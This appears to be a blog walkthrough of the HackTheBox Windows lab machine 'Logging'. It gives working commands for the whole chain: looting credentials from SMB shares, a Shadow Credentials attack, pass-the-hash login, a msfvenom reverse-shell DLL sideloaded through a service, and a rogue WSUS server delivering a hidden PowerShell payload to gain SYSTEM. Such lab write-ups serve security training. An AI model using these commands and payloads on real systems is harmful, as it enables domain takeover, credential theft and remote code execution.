---
title: "Hackthebox Logging Walkthrough"
description: "Hackthebox Logging Walkthrough"
date: 2026-12-24 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Logging,Walkthrough,Windows]
image :
    path : /assets/img/logging/banner.png
---

- Logging is a Windows Medium Level Machine . it starts with credentials for a low privileged domain user , and a readable Logs share on the domain controller leaks the svc_recovery password inside a trace file . svc_recovery sits in the Protected Users group , so i bypass that by switching to Kerberos and rolling the password year forward , then abuse a Shadow Credentials attack to take over a machine account . from there a custom UpdateMonitor service DLL side loads whatever ZIP i drop , giving execution as jaylee.clifton , and finally a trusted but redirectable WSUS server plus AD CS lets me push a malicious update and land as NT AUTHORITY\SYSTEM .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

As is common in real life pentests , the box starts with credentials for the account `wallace.everette` / `Welcome2026@` . i added the host to my hosts file first .

```
echo "10.129.21.84  logging.htb dc01.logging.htb" | sudo tee -a /etc/hosts
```

A full nmap scan shows a classic domain controller , with the extra 8530 / 8531 WSUS ports standing out .

```
nmap -sC -sV -p- 10.129.21.84 --min-rate=5000
```

```
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
88/tcp    open  kerberos-sec
139/tcp   open  netbios-ssn
389/tcp   open  ldap          Domain: logging.htb
445/tcp   open  microsoft-ds
5985/tcp  open  http          WinRM
8530/tcp  open  http          Microsoft IIS httpd 10.0
8531/tcp  open  ssl/unknown
9389/tcp  open  mc-nmf        .NET Message Framing
```

![](/assets/img/logging/20260419133728.png)

With the starting creds i enumerate SMB shares and find a readable Logs share on the DC .

```
smbclient -L //10.129.21.84 -U 'logging.htb\wallace.everette%Welcome2026@'
```

```
	Sharename       Type      Comment
	---------       ----      -------
	Logs            Disk      
	NETLOGON        Disk      Logon server share 
	SYSVOL          Disk      Logon server share 
	WSUSTemp        Disk      A network share used by Local Publishing from a Remote WSUS Console Instance.
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

i connect to the Logs share and pull every file down .

```
smbclient //10.129.21.84/Logs -U 'logging.htb\wallace.everette%Welcome2026@'
smb: \> recurse ON
smb: \> prompt OFF
smb: \> mget *
```

Reading through the four files , the IdentitySync trace log leaks a bind user and password in a verbose connection dump .

```
cat IdentitySync_Trace_20260219.log
```

```
[VERBOSE] ConnectionContext Dump: { Domain: "logging.htb", Server: "DC01", BindUser: "LOGGING\svc_recovery", BindPass: "Em3rg3ncyPa$$2025", Timeout: 30 }
```

Trying those creds straight away over SMB fails with STATUS_ACCOUNT_RESTRICTION .

```
nxc smb DC01.logging.htb -u svc_recovery -p 'Em3rg3ncyPa$$2025'
```

```
[-] logging.htb\svc_recovery:Em3rg3ncyPa$$2025 STATUS_ACCOUNT_RESTRICTION
```

![](/assets/img/logging/20260419145845.png)

Running BloodHound shows why . svc_recovery is a member of the Protected Users group , which blocks NTLM and forces Kerberos . it also has GenericWrite over the machine account `msa_health$` , which i will abuse next .

```
bloodhound-python -u wallace.everette -p 'Welcome2026@' -c All -d logging.htb -ns 10.129.21.84 --zip
```

![](/assets/img/logging/20260419150009.png)

The password looked outdated (it ends in 2025) , so i switch to Kerberos with `-k` and roll the year forward to `2026` . that combination works .

```
nxc smb DC01.logging.htb -u svc_recovery -p 'Em3rg3ncyPa$$2026' -k
```

![](/assets/img/logging/20260419151501.png)

With a working Kerberos login i grab a TGT and set it as my ticket cache .

```
nxc smb 10.129.21.84 -u 'svc_recovery' -p 'Em3rg3ncyPa$$2026' -d logging.htb -k --generate-tgt 'svc_recovery'
export KRB5CCNAME=svc_recovery.ccache
```

Now i use the GenericWrite over `msa_health$` for a Shadow Credentials attack with Certipy , which hands me the NT hash of the machine account .

```
certipy-ad shadow auto -u 'svc_recovery@logging.htb' -dc-ip 10.129.21.84 -target DC01.logging.htb -account msa_health$ -k
```

![](/assets/img/logging/20260419151523.png)

That hash is enough to log in over WinRM as the machine account .

```
evil-winrm -i DC01.logging.htb -u 'msa_health$' -H 603fc24ee01a9409f83c9d1d701485c5
```

Local enumeration turns up a custom service called UpdateMonitor . downloading the binary and running strings shows it reads a ZIP from a user writable path , extracts it , loads `settings_update.dll` and calls its `PreUpdateCheck` export . a monitor script confirms the scheduled task runs as `jaylee.clifton` .

```
$service = New-Object -ComObject "Schedule.Service"
$service.Connect()
$task = $service.GetFolder("\").GetTask("UpdateChecker Agent")
$task.Definition.Principal.UserId
```

![](/assets/img/logging/20260419152307.png)

So i build a malicious DLL , zip it up , and drop it into the monitored directory . i use a 32bit payload to match the service .

```
msfvenom -p windows/shell_reverse_tcp LHOST=tun0 LPORT=4422 -f dll -o settings_update.dll
zip Settings_Update.zip settings_update.dll
```

```
Move-Item .\Settings_Update.zip C:\ProgramData\UpdateMonitor\
icacls 'C:\ProgramData\UpdateMonitor\Settings_Update.zip' /grant 'Everyone:(F)'
```

After the next 3 minute cycle the service extracts and loads the DLL , and my listener catches a shell as jaylee.clifton . the user flag is on their desktop .

```
type c:\Users\jaylee.clifton\Desktop\user.txt
```

![](/assets/img/logging/20260419152726.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

In jaylee.clifton's Documents there is a remediation ticket describing a broken Windows Update setup . the admin pointed the machine at a custom WSUS server `wsus.logging.htb` and built a ForceSync scheduled task that clears update data and restarts the update service every 120 seconds . a custom WSUS endpoint plus a forced update cycle is the textbook recipe for WSUS privilege escalation .

![](/assets/img/logging/20260419154748.png)

jaylee.clifton is a member of the IT group , which has enrollment rights on the UpdateSrv certificate template . to drive the attack i first pull a TGT delegation ticket for jaylee with Rubeus .

```
./Rubeus.exe tgtdeleg /nowrap
```

Using that i request a certificate for `wsus.logging.htb` through AD CS with Certipy and convert it to PEM for the rogue server .

```
certipy-ad req -dns 'wsus.logging.htb' -subject 'CN=wsus.logging.htb' -out wsus
openssl pkcs12 -in wsus.pfx -out wsus.pem -nodes -passin pass:
```

![](/assets/img/logging/20260419155457.png)

Next i poison DNS so `wsus.logging.htb` resolves to my attacker IP , then confirm the record from the box .

```
dnstool.py -r wsus.logging.htb ...
Resolve-DnsName wsus.logging.htb
```

Finally i stand up a rogue WSUS server with wsuks , serving my certificate and a hidden PowerShell payload as the malicious update .

```
python -m wsuks.wsuks --serve-only --tls-cert ./wsus.pem --WSUS-Port 8531 -I tun0 -c "/accepteula /s powershell.exe -NoP -NonI -W Hidden -Enc $ENC" --debug
```

![](/assets/img/logging/20260419160151.png)

When the ForceSync task fires , the machine pulls my update over the trusted WSUS channel and executes it as SYSTEM , giving me a shell and the root flag .

```
type C:\Users\toby.brynleigh\Desktop\root.txt
```

![](/assets/img/logging/20260419160225.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
